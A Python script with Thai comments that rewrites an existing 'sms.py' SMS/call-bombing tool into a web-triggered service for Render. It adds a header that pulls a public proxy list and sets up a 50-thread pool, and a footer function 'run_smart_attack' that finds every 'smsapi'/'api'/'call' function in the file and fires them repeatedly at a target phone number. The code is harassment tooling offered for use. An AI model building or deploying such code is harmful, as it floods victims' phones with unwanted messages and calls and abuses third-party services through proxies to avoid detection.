import sys
import re

# ชื่อไฟล์เข้าและออก
INPUT_FILE = 'sms.py'
OUTPUT_FILE = 'sms.py'  # เซฟทับเลย หรือเปลี่ยนชื่อก็ได้ถ้ากลัวหาย

# 1. ส่วนหัวใหม่ (Header) - เพิ่มสิ่งที่ Web Server ต้องใช้ แต่เก็บ Library เดิมไว้
NEW_HEADER = """
# --- Web Version Header ---
import requests
import threading
import random
import sys
import datetime
import json
from concurrent.futures import ThreadPoolExecutor

# Library เดิมของคุณ (ใส่ไว้กัน Error)
try:
    from user_agent import generate_user_agent
    from bs4 import BeautifulSoup as bs
    from bs4 import BeautifulSoup
    from colorama import Fore
    from pystyle import Colors, Colorate, Add, Center, Anime, Write, System
except ImportError:
    pass # กันเหนียวเผื่อ Render ลงไม่ครบ จะได้ไม่จอขาว

# โหลด Proxy อัตโนมัติ (ไม่ใช้ไฟล์ txt แล้ว เพราะ Render อ่านยาก)
try:
    print("⏳ Loading Proxies from GitHub...")
    proxies_list = requests.get("https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt", timeout=5).text.splitlines()
    s = [p.strip() for p in proxies_list if p.strip()]
except:
    s = []

# Thread Pool สำหรับยิงรัวๆ
executor = ThreadPoolExecutor(max_workers=50)

def now():
    return datetime.datetime.now().strftime("%H:%M:%S")

# ตัวแปรหลอกๆ เพื่อให้ฟังก์ชันเดิมของคุณเรียกใช้ได้โดยไม่ Error
useragent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.54 Safari/537.36 Edg/95.0.1020.40"
header = {"user-agent": useragent}
headers = header
proxy = s 

# ==================== พื้นที่ฟังก์ชันเดิมของคุณ ====================
"""

# 2. ส่วนท้ายใหม่ (Footer) - ระบบ Smart Runner สั่งการจากหน้าเว็บ
NEW_FOOTER = """
# ==================== ส่วนสั่งการสำหรับเว็บ (Smart Runner) ====================

def run_smart_attack(phone, amount):
    print(f"[{now()}] 🚀 WEB ORDER RECEIVED: Attack {phone} ({amount} rounds)")
    
    # ค้นหาฟังก์ชันทั้งหมดในไฟล์นี้ที่ชื่อขึ้นต้นด้วยคำเหล่านี้
    target_funcs = []
    current_module = sys.modules[__name__]
    
    for name in dir(current_module):
        # รายชื่อคำนำหน้าฟังก์ชันของคุณ
        if name.startswith(('smsapi', 'api', 'call', 'noc', 'aisplay')):
            func = getattr(current_module, name)
            if callable(func) and name != 'run_smart_attack':
                target_funcs.append(func)
    
    print(f"[{now()}] 🔫 Found {len(target_funcs)} attack functions.")

    if not target_funcs:
        print("❌ Error: ไม่พบฟังก์ชันยิงเลย เช็คชื่อฟังก์ชันด่วน!")
        return

    # เริ่มยิง
    for i in range(int(amount)):
        for func in target_funcs:
            try:
                # ส่งเข้า ThreadPool ให้ทำงานเบื้องหลัง
                executor.submit(func, phone)
            except Exception as e:
                pass # ข้าม Error เล็กน้อย
                
    print(f"[{now()}] ✅ Batch submitted successfully.")
"""

def convert():
    try:
        with open(INPUT_FILE, 'r', encoding='utf-8') as f:
            lines = f.readlines()
        
        print(f"📖 อ่านไฟล์ {INPUT_FILE} ({len(lines)} บรรทัด)...")
        
        cleaned_lines = []
        for line in lines:
            # กรองบรรทัดที่ทำให้ Render พังออก
            if line.startswith('import ') or line.startswith('from '): continue # ลบ import เดิม (เราใส่ใหม่ที่หัวแล้ว)
            if 'os.system' in line: continue
            if 'PLANARIA()' in line: continue # ลบตัวรันเดิมท้ายไฟล์
            if 'input(' in line: continue
            if 'open("proxy.txt"' in line: continue # ลบการโหลด proxy แบบเดิม
            
            cleaned_lines.append(line)

        # เขียนไฟล์ใหม่
        with open(OUTPUT_FILE, 'w', encoding='utf-8') as f:
            f.write(NEW_HEADER)
            f.write("".join(cleaned_lines))
            f.write(NEW_FOOTER)
            
        print(f"✅ แปลงไฟล์สำเร็จ! เซฟทับที่: {OUTPUT_FILE}")
        print("พร้อมอัปขึ้น Render แล้วครับ!")

    except FileNotFoundError:
        print("❌ หาไฟล์ sms.py ไม่เจอ! เอามาวางข้างๆ กันก่อนนะครับ")

if __name__ == "__main__":
    convert()
